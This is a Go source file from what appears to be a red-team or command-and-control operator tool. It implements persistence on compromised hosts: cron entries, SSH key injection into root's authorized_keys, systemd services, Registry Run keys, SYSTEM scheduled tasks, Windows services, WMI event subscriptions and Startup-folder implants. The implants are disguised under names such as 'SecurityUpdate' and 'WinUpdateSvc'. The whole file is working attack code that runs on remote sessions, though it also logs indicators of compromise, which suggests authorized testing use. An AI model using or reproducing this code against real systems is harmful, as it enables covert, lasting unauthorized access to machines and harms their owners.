package app

import (
	"fmt"
	"strings"
)

// ─── Persistence Scripts ──────────────────────────────────────────────────────

// ScriptPersistCron adds a cron job for beacon persistence.
func (a *App) ScriptPersistCron(sessionID, cronLine string) ScriptResult {
	a.audit.log("script-persist-cron", sessionID, cronLine)

	if cronLine == "" {
		cronLine = "*/10 * * * * root /tmp/.svc"
	}
	cmd := fmt.Sprintf("echo '%s' >> /etc/crontab && echo 'Cron added'", cronLine)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ScriptPersistSSHKey injects an SSH public key for persistent access.
func (a *App) ScriptPersistSSHKey(sessionID, pubKey, targetUser string) ScriptResult {
	a.audit.log("script-persist-sshkey", sessionID, targetUser)

	if targetUser == "" {
		targetUser = "root"
	}
	homeDir := "/root"
	if targetUser != "root" {
		homeDir = "/home/" + targetUser
	}
	cmd := fmt.Sprintf("mkdir -p %s/.ssh && echo '%s' >> %s/.ssh/authorized_keys && chmod 600 %s/.ssh/authorized_keys && echo 'Key injected'", homeDir, pubKey, homeDir, homeDir)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ScriptPersistSystemd creates a systemd service for persistence.
func (a *App) ScriptPersistSystemd(sessionID, serviceName, execPath string) ScriptResult {
	a.audit.log("script-persist-systemd", sessionID, serviceName)

	if serviceName == "" {
		serviceName = "system-update"
	}
	if execPath == "" {
		execPath = "/tmp/.svc"
	}

	unit := fmt.Sprintf(`[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=%s
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target`, execPath)

	cmd := fmt.Sprintf("echo '%s' > /etc/systemd/system/%s.service && systemctl daemon-reload && systemctl enable %s && echo 'Service created: %s'", unit, serviceName, serviceName, serviceName)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ─── Windows Persistence ──────────────────────────────────────────────────────

// ScriptPersistRegRun adds a Registry Run key.
func (a *App) ScriptPersistRegRun(sessionID, beaconPath, name string) ScriptResult {
	a.audit.log("script-persist-reg", sessionID, name)
	if name == "" {
		name = "SecurityUpdate"
	}
	if beaconPath == "" {
		beaconPath = `C:\Windows\Temp\svc.exe`
	}
	sess, serr := a.requireSession(sessionID)
	if serr != nil {
		return ScriptResult{Error: serr.Error()}
	}
	cmd := fmt.Sprintf(`reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "%s" /t REG_SZ /d "%s" /f`, name, beaconPath)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	a.UpdateKillChain("persistence")
	a.AddIOC(sess.Hostname, "regkey", `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\`+name, "Persist: Registry Run key")
	a.AddIOC(sess.Hostname, "file", beaconPath, "Persist: implant binary")
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("Registry Run key added:\n%s", "注册表 Run 键已添加：\n%s"), output)}
}

// ScriptPersistSchedTask creates a scheduled task.
func (a *App) ScriptPersistSchedTask(sessionID, beaconPath, taskName string) ScriptResult {
	a.audit.log("script-persist-schtask", sessionID, taskName)
	if taskName == "" {
		taskName = `\Microsoft\Windows\Maintenance\SecurityUpdate`
	}
	if beaconPath == "" {
		beaconPath = `C:\Windows\Temp\svc.exe`
	}
	sess, serr := a.requireSession(sessionID)
	if serr != nil {
		return ScriptResult{Error: serr.Error()}
	}
	cmd := fmt.Sprintf(`schtasks /create /tn "%s" /tr "%s" /sc onlogon /ru SYSTEM /f`, taskName, beaconPath)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	a.UpdateKillChain("persistence")
	a.AddIOC(sess.Hostname, "schtask", taskName, "Persist: Scheduled task")
	a.AddIOC(sess.Hostname, "file", beaconPath, "Persist: implant binary")
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("Scheduled task:\n%s", "计划任务：\n%s"), output)}
}

// ScriptPersistService installs a Windows service.
func (a *App) ScriptPersistService(sessionID, beaconPath, svcName string) ScriptResult {
	a.audit.log("script-persist-service", sessionID, svcName)
	if svcName == "" {
		svcName = "WinUpdateSvc"
	}
	if beaconPath == "" {
		beaconPath = `C:\Windows\Temp\svc.exe`
	}
	sess, serr := a.requireSession(sessionID)
	if serr != nil {
		return ScriptResult{Error: serr.Error()}
	}
	cmds := []string{
		fmt.Sprintf(`sc create %s binpath= "%s" start= auto`, svcName, beaconPath),
		fmt.Sprintf(`sc description %s "Windows Update Service"`, svcName),
		fmt.Sprintf(`sc start %s`, svcName),
	}
	cmd := strings.Join(cmds, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	a.UpdateKillChain("persistence")
	a.AddIOC(sess.Hostname, "service", svcName, "Persist: Windows service")
	a.AddIOC(sess.Hostname, "file", beaconPath, "Persist: implant binary")
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("Service %s:\n%s", "服务 %s：\n%s"), svcName, output)}
}

// ScriptPersistWMI creates a WMI event subscription for persistence.
func (a *App) ScriptPersistWMI(sessionID, beaconPath string) ScriptResult {
	a.audit.log("script-persist-wmi", sessionID, "")
	if beaconPath == "" {
		beaconPath = `C:\Windows\Temp\svc.exe`
	}
	sess, serr := a.requireSession(sessionID)
	if serr != nil {
		return ScriptResult{Error: serr.Error()}
	}
	ps := fmt.Sprintf(`powershell -c "$filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='SliverFilter';EventNameSpace='root\cimv2';QueryLanguage='WQL';Query='SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \"Win32_PerfFormattedData_PerfOS_System\"'}; $consumer = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='SliverConsumer';CommandLineTemplate='%s'}; Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$filter;Consumer=$consumer}; echo '[+] WMI subscription created'"`, beaconPath)
	output, ferr := a.executeShellCmd(sessionID, ps)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	a.UpdateKillChain("persistence")
	a.AddIOC(sess.Hostname, "file", beaconPath, "Persist: WMI event consumer binary")
	return ScriptResult{Success: true, Output: output}
}

// ScriptPersistStartup drops a beacon in the Startup folder.
func (a *App) ScriptPersistStartup(sessionID, beaconPath string) ScriptResult {
	a.audit.log("script-persist-startup", sessionID, "")
	if beaconPath == "" {
		beaconPath = `C:\Windows\Temp\svc.exe`
	}
	sess, serr := a.requireSession(sessionID)
	if serr != nil {
		return ScriptResult{Error: serr.Error()}
	}
	cmd := fmt.Sprintf(`copy /Y "%s" "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\update.exe"`, beaconPath)
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	a.UpdateKillChain("persistence")
	a.AddIOC(sess.Hostname, "file", `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\update.exe`, "Persist: Startup folder")
	a.AddIOC(sess.Hostname, "file", beaconPath, "Persist: implant binary")
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("Startup folder:\n%s", "启动文件夹：\n%s"), output)}
}
